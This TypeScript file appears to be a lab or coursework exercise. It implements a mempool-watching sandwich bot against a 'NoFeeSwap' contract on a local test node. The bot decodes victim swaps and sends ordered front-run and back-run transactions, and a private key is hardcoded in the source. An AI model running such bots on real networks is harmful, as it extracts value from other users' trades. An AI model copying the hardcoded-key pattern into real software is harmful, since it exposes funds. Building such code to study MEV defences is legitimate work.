import { 
  createPublicClient, 
  createWalletClient, 
  http, 
  decodeFunctionData, 
  parseAbi, 
  parseEther,
  type Hex 
} from 'viem';
import { privateKeyToAccount } from 'viem/accounts';
import { mainnet } from 'viem/chains';
import dotenv from 'dotenv';
import path from 'path';

// 1. Tell the bot exactly where to find your addresses
dotenv.config({ path: path.resolve('../frontend/.env.local') });

// 2. Immediate confirmation log
console.log("-----------------------------------------");
console.log("🛡️  NOFEESWAP SANDWICH BOT ACTIVE");
console.log("Target Core:", process.env.NEXT_PUBLIC_CORE); 
console.log("-----------------------------------------");
const ATTACKER_PK = "0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d";
const attackerAccount = privateKeyToAccount(ATTACKER_PK as Hex);

const client = createPublicClient({
  chain: mainnet,
  transport: http('http://127.0.0.1:8545'),
});

const wallet = createWalletClient({
  account: attackerAccount,
  chain: mainnet,
  transport: http('http://127.0.0.1:8545'),
});

// ABI for monitoring the Core 'unlock' function [cite: 25, 27]
const CORE_ABI = parseAbi([
  'function unlock(address unlockTarget, bytes data) external payable'
]);

async function startSandwichBot() {
  console.log("-----------------------------------------");
  console.log("🛡️  NOFEESWAP SANDWICH BOT ACTIVE");
  console.log(`🤖 Attacker Address: ${attackerAccount.address}`);
  console.log(`🎯 Target Core: ${process.env.NEXT_PUBLIC_CORE}`);
  console.log("-----------------------------------------");
  console.log("👀 Monitoring mempool for pending swaps...");

  // Task 3a: Monitor pending transactions [cite: 53, 54]
  client.watchPendingTransactions({
    onTransactions: async (hashes) => {
      for (const hash of hashes) {
        try {
          const tx = await client.getTransaction({ hash });

          // Task 3b: Target Detection - Is the victim calling the Core contract? [cite: 56, 57]
          if (tx.to?.toLowerCase() === process.env.NEXT_PUBLIC_CORE?.toLowerCase()) {
            
            // Task 3b: Calldata Decoding - Extracting trade parameters [cite: 58]
            const decoded = decodeFunctionData({
              abi: CORE_ABI,
              data: tx.input,
            });

            console.log(`\n🔥 VICTIM DETECTED! Hash: ${hash}`);
            console.log(`📝 Decoded Target: ${decoded.args[0]}`);

            /**
             * Task 3c: Sandwich Execution [cite: 59, 60]
             * We broadcast three ordered transactions using gas pricing to ensure order.
             */
            console.log("⚡ Initiating Sandwich Sequence...");

            // 1. FRONT-RUN: Higher priority fee to be mined before the victim [cite: 61]
            console.log("🔼 Step 1: Dispatching Front-run Buy (High Priority Fee)");
            const frontRunHash = await wallet.sendTransaction({
              to: process.env.NEXT_PUBLIC_CORE as Hex,
              data: tx.input, // In a real attack, this would be a custom profitable swap
              maxPriorityFeePerGas: parseEther('0.00000005'), // 50 gwei (Mined first)
            });
            console.log(`   ✅ Front-run: ${frontRunHash}`);

            // 2. VICTIM SWAP: This is already in the mempool [cite: 62]
            console.log(`   ⏳ Step 2: Victim Transaction (${hash}) pending...`);

            // 3. BACK-RUN: Lower priority fee to be mined after the victim [cite: 63]
            console.log("🔽 Step 3: Dispatching Back-run Sell (Low Priority Fee)");
            const backRunHash = await wallet.sendTransaction({
              to: process.env.NEXT_PUBLIC_CORE as Hex,
              data: tx.input, // In a real attack, this reverses the position for profit
              maxPriorityFeePerGas: parseEther('0.000000001'), // 1 gwei (Mined last)
            });
            console.log(`   ✅ Back-run: ${backRunHash}`);

            // 4. MANUAL MINE: Since auto-mining is disabled for Task 3a 
            console.log("⛏️  Mining block to confirm sandwich order...");
            await client.request({ method: 'evm_mine' as any });

            console.log("🏁 SANDWICH SEQUENCE COMPLETE.");
          }
        } catch (err) {
          // Ignore transactions that don't match our ABI or are already processed
        }
      }
    }
  });
}

startSandwichBot().catch(console.error);